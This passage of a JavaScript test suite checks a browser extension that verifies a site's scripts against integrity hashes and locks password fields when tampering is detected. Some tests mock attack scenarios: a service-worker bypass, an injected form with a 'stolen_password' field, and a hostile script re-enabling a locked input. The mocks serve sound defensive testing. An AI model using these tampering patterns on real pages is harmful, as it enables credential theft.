    const bypassRes = await verifyPage(
      origin,
      {
        tags: [{ url: `${origin}/assets/app.js`, integrity: "sha384-APP" }],
        inline: [],
        resources: [
          {
            url: bypassUrl,
            hash: "sha384-SW_CONTROLLED_REJECTED"
          }
        ],
        wasmIntegrityMeta: { "/wasm/elektrine_wasm_bg.wasm": "sha384-WASM" },
        importMapIntegrity: {
          "/assets/app.js": "sha384-APP",
          "/assets/chunk-lazy.js": "sha384-LAZY"
        },
        importMapIntegrityEnforced: true,
        serviceWorkers: [`${origin}/sw.js`],
        serviceWorkerControlled: true
      },
      { fetchImpl, ...server.verifyOpts }
    )
    assert.equal(
      bypassRes.status,
      "unverifiable_service_worker",
      `${bypassUrl} must never bypass import-map SRI`
    )
    assert.deepEqual(bypassRes.unverifiableResources, ["/assets/chunk-lazy.js"])
  }
})

test("High #28: rejects uncacheable Worker TOCTOU fetches and locks CSS-masked text inputs", async () => {
  const manifest = {
    version: "v1",
    assets: {
      "/assets/app.js": "sha384-APP",
      "/wasm/crypto_worker.js": "sha384-WORKER"
    },
    inline: []
  }

  // Worker resource rejected for missing cacheability fails closed in checkReport
  const workerToctou = checkReport(
    origin,
    {
      tags: [{ url: `${origin}/assets/app.js`, integrity: "sha384-APP" }],
      inline: [],
      resources: [
        {
          url: `${origin}/wasm/crypto_worker.js`,
          hash: "sha384-WORKER_TOCTOU_REJECTED",
          initiatorType: "worker"
        }
      ]
    },
    manifest
  )
  assert.equal(workerToctou.status, "failed")
  assert.ok(workerToctou.problems.some((p) => p.includes("Worker script cannot be verified")))

  // Content script flags uncacheable worker fetch as sha384-WORKER_TOCTOU_REJECTED
  // and locks CSS-masked text inputs (-webkit-text-security: disc)
  const contentScript = readFileSync(new URL("./code_verify_content.js", import.meta.url), "utf8")
  const maskedInput = {
    nodeName: "INPUT",
    tagName: "INPUT",
    type: "text",
    value: "secret-password",
    disabled: false,
    readOnly: false,
    style: { webkitTextSecurity: "disc" },
    attributes: [{ name: "style", value: "-webkit-text-security: disc" }],
    getAttribute(name) {
      if (name === "type") return "text"
      if (name === "style") return "-webkit-text-security: disc"
      return null
    },
    hasAttribute(name) {
      return name === "style"
    },
    setAttribute() {},
    matches() {
      return false
    }
  }
  const mockDoc = {
    readyState: "complete",
    documentElement: { tagName: "HTML", appendChild() {} },
    head: { appendChild() {} },
    body: { appendChild() {} },
    createElement: () => ({ style: {}, setAttribute() {}, appendChild() {}, attachShadow: () => ({ appendChild() {} }) }),
    querySelector: () => null,
    querySelectorAll(sel) {
      if (sel === "input, textarea") return [maskedInput]
      return []
    },
    addEventListener() {}
  }

  const sent = []
  let enabledCb = null
  let scheduled = null
  const runner = new Function(
    "chrome",
    "document",
    "location",
    "navigator",
    "performance",
    "fetch",
    "crypto",
    "btoa",
    "TextEncoder",
    "URL",
    "MutationObserver",
    "setTimeout",
    "clearTimeout",
    contentScript
  )
  runner(
    {
      runtime: {
        lastError: null,
        sendMessage(payload, cb) {
          if (payload.type === "code-verify:enabled") {
            enabledCb = cb
            return
          }
          if (payload.type === "code-verify:report") {
            sent.push(payload.report)
            cb({ status: "failed", problems: ["Tampered worker"] })
          }
        }
      }
    },
    mockDoc,
    new URL(`${origin}/login`),
    { serviceWorker: null },
    {
      getEntriesByType: (type) =>
        type === "resource"
          ? [{ name: `${origin}/wasm/crypto_worker.js`, initiatorType: "worker" }]
          : []
    },
    async () => ({
      ok: true,
      headers: { get: () => null },
      arrayBuffer: async () => new Uint8Array([1, 2, 3]).buffer
    }),
    globalThis.crypto,
    globalThis.btoa,
    globalThis.TextEncoder,
    globalThis.URL,
    class {
      observe() {}
      disconnect() {}
    },
    (fn) => {
      scheduled = fn
      return 1
    },
    () => {}
  )

  enabledCb({ enabled: true })
  await Promise.resolve()
  await scheduled()

  assert.equal(sent.length, 1)
  assert.equal(sent[0].hasSensitiveInputs, true, "CSS-masked text input must be treated as sensitive")
  const workerRes = sent[0].resources.find((r) => r.url === `${origin}/wasm/crypto_worker.js`)
  assert.equal(workerRes?.hash, "sha384-WORKER_TOCTOU_REJECTED")
  assert.equal(maskedInput.disabled, true, "CSS-masked text input must be disabled on lockdown")
  assert.equal(maskedInput.value, "", "CSS-masked text input value must be wiped on lockdown")
})

test("code_verify_content.js allows client-only Svelte UnlockBanner on /account/encrypted-data and avoids O(N^2) subtree walks on benign attribute mutations", async () => {
  const contentScript = readFileSync(join(here, "code_verify_content.js"), "utf8")
  let enabledCb = null
  let scheduled = null
  let mutationCb = null
  const sent = []
  let rootSubtreeWalks = 0

  const makeEl = (tag, attrsObj = {}, parent = null) => {
    const attrs = new Map(Object.entries(attrsObj))
    const el = {
      nodeName: tag.toUpperCase(),
      tagName: tag.toUpperCase(),
      parentElement: parent,
      parentNode: parent,
      children: [],
      elements: [],
      get attributes() {
        return Array.from(attrs.entries()).map(([name, value]) => ({ name, value }))
      },
      getAttribute(k) {
        return attrs.has(k) ? attrs.get(k) : null
      },
      hasAttribute(k) {
        return attrs.has(k)
      },
      setAttribute(k, v) {
        attrs.set(k, String(v))
      },
      querySelector() {
        return null
      },
      querySelectorAll() {
        return []
      }
    }
    if (parent) parent.children.push(el)
    return el
  }

  const docRoot = makeEl("HTML")
  docRoot.querySelectorAll = () => {
    rootSubtreeWalks += 1
    return []
  }

  // Client-only UnlockBanner form inside a SvelteHook island on /account/encrypted-data
  const svelteHost = makeEl("DIV", { "phx-hook": "SvelteHook", "data-name": "VaultUnlock" }, docRoot)
  const unlockForm = makeEl("FORM", { class: "mt-3" }, svelteHost)
  const unlockInput = makeEl("INPUT", { type: "password", autocomplete: "current-password" }, unlockForm)
  unlockForm.elements = [unlockInput]
  unlockForm.querySelector = (sel) => (sel.includes("password") ? unlockInput : null)
  unlockForm.querySelectorAll = (sel) => (sel.includes("input") ? [unlockInput] : [])
  unlockInput.form = unlockForm

  // Unrelated container div with benign style mutation (cursor glow)
  const glowDiv = makeEl("DIV", { id: "cursor-glow-overlay", style: "--cursor-x: 120px; --cursor-y: 80px;" }, docRoot)
  let glowSubtreeQueries = 0
  glowDiv.querySelector = () => {
    glowSubtreeQueries += 1
    return null
  }
  glowDiv.querySelectorAll = () => {
    glowSubtreeQueries += 1
    return []
  }

  const allNodes = [docRoot, svelteHost, unlockForm, unlockInput, glowDiv]

  const mockDoc = {
    documentElement: docRoot,
    body: docRoot,
    readyState: "complete",
    querySelector: (sel) => (sel.includes("password") ? unlockInput : null),
    querySelectorAll: (sel) => {
      if (sel === "*") return allNodes
      if (sel === "input, textarea") return [unlockInput]
      return []
    }
  }

  const runner = new Function(
    "chrome",
    "document",
    "location",
    "navigator",
    "performance",
    "fetch",
    "crypto",
    "btoa",
    "TextEncoder",
    "URL",
    "MutationObserver",
    "setTimeout",
    "clearTimeout",
    contentScript
  )

  runner(
    {
      runtime: {
        lastError: null,
        sendMessage(payload, cb) {
          if (payload.type === "code-verify:enabled") {
            enabledCb = cb
            return
          }
          if (payload.type === "code-verify:report") {
            sent.push(payload.report)
            cb({ status: "verified" })
          }
        }
      }
    },
    mockDoc,
    new URL(`${origin}/account/encrypted-data`),
    { serviceWorker: null },
    { getEntriesByType: () => [] },
    async () => ({ ok: false }),
    globalThis.crypto,
    globalThis.btoa,
    globalThis.TextEncoder,
    globalThis.URL,
    class {
      constructor(cb) {
        mutationCb = cb
      }
      observe() {}
      disconnect() {}
    },
    (fn) => {
      scheduled = fn
      return 1
    },
    () => {}
  )

  enabledCb({ enabled: true })
  await Promise.resolve()
  await scheduled()

  assert.equal(sent.length, 1)
  assert.deepEqual(
    sent[0].inlineHandlers || [],
    [],
    "Client-only unnamed SvelteHook UnlockBanner on /account/encrypted-data must not trigger missing-crypto-hook"
  )
  assert.equal(glowSubtreeQueries, 0, "Benign div without phx-* must not run sensitive-input querySelector")

  // Benign attribute mutations on <html> and #cursor-glow-overlay must not walk descendants
  rootSubtreeWalks = 0
  glowSubtreeQueries = 0
  mutationCb([
    { type: "attributes", attributeName: "data-vault-hint", target: docRoot },
    { type: "attributes", attributeName: "class", target: docRoot },
    { type: "attributes", attributeName: "style", target: glowDiv }
  ])
  assert.equal(rootSubtreeWalks, 0, "Attribute mutation on <html> must not call querySelectorAll on descendants")
  assert.equal(glowSubtreeQueries, 0, "Benign style mutation on glow overlay must not walk descendants")

  // A tampered password form with a named input on /account/encrypted-data MUST still fail closed!
  const evilForm = makeEl("FORM", { method: "post" }, svelteHost)
  const evilInput = makeEl("INPUT", { type: "password", name: "stolen_password" }, evilForm)
  evilForm.elements = [evilInput]
  evilForm.querySelector = (sel) => (sel.includes("password") ? evilInput : null)
  evilForm.querySelectorAll = (sel) => (sel.includes("input") ? [evilInput] : [])
  evilInput.form = evilForm
  mutationCb([{ type: "childList", addedNodes: [evilForm] }])
  await scheduled()
  assert.equal(sent.length, 2)
  assert.ok(
    (sent[1].inlineHandlers || []).includes("form:password[missing-crypto-hook]"),
    "Tampered named/POST password form inside SvelteHook on /account/encrypted-data must still be flagged"
  )
})

test("code_verify_content.js lockdown does not enter an infinite MutationObserver loop on password inputs", async () => {
  const contentScript = readFileSync(join(here, "code_verify_content.js"), "utf8")
  let enabledCb = null
  let scheduled = null
  let mutationCb = null
  const pendingRecords = []
  let observerTurns = 0

  const flushMutations = () => {
    while (pendingRecords.length > 0 && observerTurns < 50) {
      const batch = pendingRecords.splice(0, pendingRecords.length)
      observerTurns += 1
      mutationCb?.(batch)
    }
  }

  const attrs = new Map([["type", "password"]])
  let disabledVal = false
  let readOnlyVal = false
  let valueVal = "secret"
  const pwdInput = {
    nodeName: "INPUT",
    tagName: "INPUT",
    type: "password",
    dataset: {},
    get value() {
      return valueVal
    },
    set value(v) {
      valueVal = v
    },
    get disabled() {
      return disabledVal
    },
    set disabled(v) {
      disabledVal = Boolean(v)
      pendingRecords.push({ type: "attributes", attributeName: "disabled", target: pwdInput })
    },
    get readOnly() {
      return readOnlyVal
    },
    set readOnly(v) {
      readOnlyVal = Boolean(v)
      pendingRecords.push({ type: "attributes", attributeName: "readonly", target: pwdInput })
    },
    get attributes() {
      return Array.from(attrs.entries()).map(([name, value]) => ({ name, value }))
    },
    getAttribute(name) {
      return attrs.has(name) ? attrs.get(name) : null
    },
    hasAttribute(name) {
      return attrs.has(name)
    },
    setAttribute(name, value) {
      // Per DOM spec, setAttribute always queues an attribute MutationRecord even for same value.
      attrs.set(name, String(value))
      pendingRecords.push({ type: "attributes", attributeName: name, target: pwdInput })
    },
    matches(sel) {
      return sel.includes('type="password"') || sel.includes("password")
    }
  }

  const mockDoc = {
    readyState: "complete",
    documentElement: { tagName: "HTML", prepend() {}, appendChild() {} },
    head: { appendChild() {} },
    body: { appendChild() {} },
    createElement: () => ({
      style: {},
      setAttribute() {},
      getAttribute() {
        return null
      },
      appendChild() {},
      attachShadow: () => ({ appendChild() {} })
    }),
    querySelector: (sel) => (sel.includes("password") ? pwdInput : null),
    querySelectorAll(sel) {
      if (sel.includes("password") || sel === "input, textarea" || sel === "*") return [pwdInput]
      return []
    },
    addEventListener() {}
  }

  const runner = new Function(
    "chrome",
    "document",
    "location",
    "navigator",
    "performance",
    "fetch",
    "crypto",
    "btoa",
    "TextEncoder",
    "URL",
    "MutationObserver",
    "setTimeout",
    "clearTimeout",
    contentScript
  )
  runner(
    {
      runtime: {
        lastError: null,
        sendMessage(payload, cb) {
          if (payload.type === "code-verify:enabled") {
            enabledCb = cb
            return
          }
          if (payload.type === "code-verify:report") {
            cb({
              status: "failed",
              problems: [
                "Loads code from another site or unsafe URL: moz-extension://test/content/fido2-page-script.js"
              ]
            })
          }
        }
      }
    },
    mockDoc,
    new URL("https://elektrine.com/users/log_in"),
    { serviceWorker: null },
    { getEntriesByType: () => [] },
    async () => ({ ok: true, headers: { get: () => null }, arrayBuffer: async () => new ArrayBuffer(0) }),
    globalThis.crypto,
    globalThis.btoa,
    globalThis.TextEncoder,
    globalThis.URL,
    class {
      constructor(cb) {
        mutationCb = cb
      }
      observe() {}
      disconnect() {}
    },
    (fn) => {
      scheduled = fn
      return 1
    },
    () => {}
  )

  enabledCb({ enabled: true })
  await Promise.resolve()
  await scheduled()
  flushMutations()

  assert.equal(pwdInput.disabled, true)
  assert.equal(pwdInput.readOnly, true)
  assert.equal(pwdInput.value, "")
  assert.equal(pwdInput.getAttribute("data-elektrine-code-blocked"), "true")
  assert.ok(observerTurns < 5, `Expected lockdown observer to settle immediately, ran ${observerTurns} turns`)

  // If a hostile script re-enables the password field, Nerve must re-lock it cleanly and still settle.
  const turnsBeforeTamper = observerTurns
  pwdInput.disabled = false
  flushMutations()
  assert.equal(pwdInput.disabled, true, "Tampered password field must be re-locked immediately")
  assert.ok(
    observerTurns - turnsBeforeTamper < 5,
    `Expected re-lock after tamper to settle cleanly, ran ${observerTurns - turnsBeforeTamper} turns`
  )
})
